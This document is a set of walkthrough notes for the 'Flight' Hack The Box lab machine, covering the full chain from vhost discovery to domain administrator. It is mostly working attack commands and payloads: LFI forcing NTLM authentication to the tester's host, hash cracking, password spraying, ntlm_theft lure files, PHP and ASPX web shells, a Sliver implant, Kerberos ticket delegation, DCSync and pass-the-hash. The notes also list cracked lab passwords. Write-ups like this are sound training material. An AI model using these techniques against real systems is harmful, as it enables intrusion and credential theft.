
---

# ✈️ **Flight – HTB (Hard) | Final Combined Notes**

## **1️⃣ Recon & VHost Discovery**

Full port scan → web on **flight.htb**.

Enumerate vhosts:

```bash
ffuf -u "http://flight.htb" \
 -H "Host: FUZZ.flight.htb" \
 -w /usr/share/seclists/Discovery/DNS/subdomains-top1million-5000.txt \
 -c -t 50 -fs 229
```

or alt:

```bash
ffuf -u http://flight.htb \
 -H "Host: FUZZ.flight.htb" \
 -w /usr/share/seclists/Discovery/DNS/subdomains-top1million-5000.txt \
 -c -t 50 -fw 1546
```

**Found:**

```
school.flight.htb
```

Add to `/etc/hosts` and visit it.

---

## **2️⃣ LFI → NTLM Capture**

The site uses:

```
index.php?view=<page>
```

Test Windows path traversal:

```
http://school.flight.htb/index.php?view=C:/Windows/System32/drivers/etc/hosts
```

Works → LFI confirmed.

UNC LFI to force NTLM authentication:

```bash
responder -I tun0 -v
```

Trigger:

```
http://school.flight.htb/index.php?view=//10.10.14.59/htb
```

Responder captures **svc_apache** NTLM hash.

Crack:

```bash
john hash --wordlist=/usr/share/wordlists/rockyou.txt
```

---

## **3️⃣ SMB Enumeration**

Check privileges:

```bash
smbmap -H flight.htb -u 'svc_apache' -p 'S@Ss!K@*t13'
```

Enumerate domain users:

```bash
impacket-lookupsid svc_apache:'S@Ss!K@*t13'@flight.htb
```

Compile usernames list → test for reused creds:

```bash
crackmapexec smb flight.htb -u ./users -p 'S@Ss!K@*t13'
```

**Hit:**

```
S.Moon : S@Ss!K@*t13
```

Check their share access:

```bash
smbmap -H flight.htb -u 'S.Moon' -p 'S@Ss!K@*t13'
```

Connect:

```bash
impacket-smbclient s.moon:'S@Ss!K@*t13'@flight.htb
```

---

## **4️⃣ NTLM Theft → New User Creds (c.bum)**

S.Moon has **WRITE** in `Shared` → Good drop point.

Set up Responder again:

```bash
responder -I tun0 -v
```

Generate malicious files:

```bash
git clone https://github.com/Greenwolf/ntlm_theft
cd ntlm_theft
python3 ntlm_theft.py --generate all --server 10.10.14.11 --filename htb
```

Upload only allowed file types (`*.ini`):

```bash
impacket-smbclient s.moon:'S@Ss!K@*t13'@flight.htb
use Shared
put "NAME_OF_THE_FILE"
```

Responder catches NTLMv2 for **c.bum**.

Crack:

```bash
john --wordlist=/usr/share/wordlists/rockyou.txt hash
```

→ Password: **Tikkycoll_431012284**

---

# 🎯 **At this point:**

- svc_apache → foothold
    
- S.Moon → write access to Shared
    
- ntlm_theft → capture c.bum hash
    
- cracked password → **c.bum** creds
    
## **User: c.bum**

SMB `Web` share is writable → contains the webroot for flight.htb and school.flight.htb.

Upload minimal PHP shell:

`<?php echo system($_GET['c']); ?>`

Execute commands to transfer Sliver implant.

# **4️⃣ Privilege Escalation (Part 1)**

## **C2 Upgrade → Sliver**

Generate implant → upload → execute → Sliver session.  
Then pivot into a **RunasCs** execution to switch to **c.bum** inside Sliver.  

Flight

---

## **Internal IIS (Port 8000)**

`c.bum` is in **WebDevs**, and has write access to:

`C:\inetpub\development`

Host at `http://127.0.0.1:8000` → accessible via SOCKS5 tunnel.

Upload minimal ASPX shell:

`<%@ Page Language="C#" %> <% var p=new System.Diagnostics.Process{   StartInfo={FileName=Request["c"],UseShellExecute=false,RedirectStandardOutput=true} }; p.Start(); %> <%=p.StandardOutput.ReadToEnd()%>`

http://127.0.0.1:8000/shell.aspx?c=C:\users\public\music\htb.exe
Trigger implant from the IIS internal site → new session as:

`IIS APPPOOL\DefaultAppPool (Virtual Account)`

Flight

---

# **5️⃣ Privilege Escalation (Part 2 – Domain)**

## **Virtual Account → Machine Account**

Virtual Accounts authenticate to network as:

`DOMAIN\MACHINE$`

Use Sliver Armory → Rubeus:

`armory install rubeus 
rubeus tgtdeleg /nowrap`

Extract Base64 → `.kirbi` → `ccache`.  

Flight

---

## **Kerberos → DCSync**

cat ticket.b64 | base64 -d > ticket.kirbi 
kirbi2ccache ticket.kirbi ticket.ccache 
sudo ntpdate -u flight.htb 
KRB5CCNAME=ticket.ccache impacket-secretsdump -k -no-pass g0.flight.htb -just-dc-user Administrator -target-ip 10.129.42.88`

Retrieve Administrator NT hash.  

Flight

---

# **6️⃣ Admin Shell**

Using hash:

`impacket-psexec Administrator@flight.htb -hashes <LM:NT>`

Retrieve:

`C:\Users\Administrator\Desktop\root.txt`

---

# **🧩 Alternative Privesc (Potato)**

Virtual Account has `SeImpersonatePrivilege`.

Upload **SweetPotato** and execute:

`.\SweetPotato.exe -e EfsRpc -p <implant>`

Gains SYSTEM.